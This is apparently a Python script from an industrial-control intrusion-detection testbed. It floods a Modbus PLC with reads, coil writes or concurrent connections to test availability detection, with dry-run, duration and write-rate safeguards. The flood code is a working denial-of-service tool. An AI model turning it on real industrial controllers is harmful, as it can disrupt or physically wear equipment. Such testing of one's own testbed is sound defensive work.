"""DoS-style flood attacks -- exercises Stage 4 (availability) once it's
built. All three modes target ONLY the PLC address from ids/config.yaml --
there is no way to point this at another host, deliberately, since this is
meant to test your own testbed, not anything else on GAT-Connect.

Modes:
  read-flood  -- read coil 0 as fast as possible, to blow past
                 `poll_rate_max_per_s` (config.yaml, currently 50/s).
  write-flood -- write coil 0 repeatedly, to blow past
                 `write_rate_max_per_s` (currently 5/s). This physically
                 cycles the real SSR/motor -- rate is HARD-CAPPED at 5/s
                 regardless of what you ask for, to avoid actually wearing
                 out the relay; requires --yes.
  conn-flood  -- open many concurrent TCP connections to the Modbus port and
                 hold them, to blow past `tcp_conns_max` (currently 5).

Bounded by default (5s, modest rate) so a mistyped command doesn't hammer
the Pi indefinitely. Increase --duration/--rate deliberately once you know
what you're testing for.

    python attack/dos_flood.py --mode read-flood --yes
    python attack/dos_flood.py --mode conn-flood --connections 20 --yes
    python attack/dos_flood.py --mode write-flood --yes   # physically cycles the SSR
"""
from __future__ import annotations

import argparse
import sys
import threading
import time

from lib import labelled_run, load_config, plc_client
from pymodbus.client import ModbusTcpClient

_WRITE_FLOOD_MAX_HZ = 5.0  # hard cap -- see module docstring


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--mode", choices=["read-flood", "write-flood", "conn-flood"], required=True)
    p.add_argument("--duration", type=float, default=5.0, help="seconds to run")
    p.add_argument("--rate", type=float, default=200.0,
                    help="target requests/sec for read-flood (best-effort, single connection)")
    p.add_argument("--connections", type=int, default=10, help="concurrent connections for conn-flood")
    p.add_argument("--yes", action="store_true",
                    help="actually run against the real PLC -- without this, dry-run only")
    return p.parse_args()


def read_flood(plc: dict, duration: float, rate: float) -> None:
    client = ModbusTcpClient(plc["ip"], port=plc["port"])
    if not client.connect():
        raise ConnectionError(f"could not reach PLC at {plc['ip']}:{plc['port']}")
    period = 1.0 / rate if rate > 0 else 0.0
    sent = 0
    t0 = time.monotonic()
    try:
        while time.monotonic() - t0 < duration:
            client.read_coils(plc["coil_ssr"], count=1, device_id=plc["unit_id"])
            sent += 1
            if period:
                time.sleep(period)
    finally:
        client.close()
    elapsed = time.monotonic() - t0
    print(f"read-flood: {sent} reads in {elapsed:.1f}s ({sent / elapsed:.1f}/s achieved)")


def write_flood(plc: dict, duration: float) -> None:
    client = ModbusTcpClient(plc["ip"], port=plc["port"])
    if not client.connect():
        raise ConnectionError(f"could not reach PLC at {plc['ip']}:{plc['port']}")
    period = 1.0 / _WRITE_FLOOD_MAX_HZ
    sent = 0
    state = False
    t0 = time.monotonic()
    try:
        while time.monotonic() - t0 < duration:
            state = not state
            client.write_coil(plc["coil_ssr"], state, device_id=plc["unit_id"])
            sent += 1
            time.sleep(period)
    finally:
        client.write_coil(plc["coil_ssr"], False, device_id=plc["unit_id"])  # leave it off
        client.close()
    elapsed = time.monotonic() - t0
    print(f"write-flood: {sent} writes in {elapsed:.1f}s (capped at {_WRITE_FLOOD_MAX_HZ}/s), coil left OFF")


def conn_flood(plc: dict, duration: float, connections: int) -> None:
    clients: list[ModbusTcpClient] = []
    lock = threading.Lock()
    errors = 0

    def _open(i: int) -> None:
        nonlocal errors
        c = ModbusTcpClient(plc["ip"], port=plc["port"])
        if c.connect():
            with lock:
                clients.append(c)
        else:
            with lock:
                errors += 1

    threads = [threading.Thread(target=_open, args=(i,)) for i in range(connections)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    print(f"conn-flood: {len(clients)}/{connections} connections opened ({errors} failed), holding {duration}s")
    time.sleep(duration)
    for c in clients:
        c.close()
    print("conn-flood: closed all connections")


def main() -> int:
    args = parse_args()
    cfg = load_config()
    plc = cfg["plc"]

    if not args.yes:
        print(f"DRY RUN -- would run {args.mode} against {plc['ip']}:{plc['port']} for {args.duration}s")
        if args.mode == "write-flood":
            print(f"  (write rate hard-capped at {_WRITE_FLOOD_MAX_HZ}/s -- physically cycles the SSR)")
        print("Pass --yes to actually run this against the hardware.")
        return 0

    with labelled_run(f"dos_{args.mode.replace('-', '_')}", params=vars(args)):
        if args.mode == "read-flood":
            read_flood(plc, args.duration, args.rate)
        elif args.mode == "write-flood":
            write_flood(plc, args.duration)
        elif args.mode == "conn-flood":
            conn_flood(plc, args.duration, args.connections)
    return 0


if __name__ == "__main__":
    sys.exit(main())
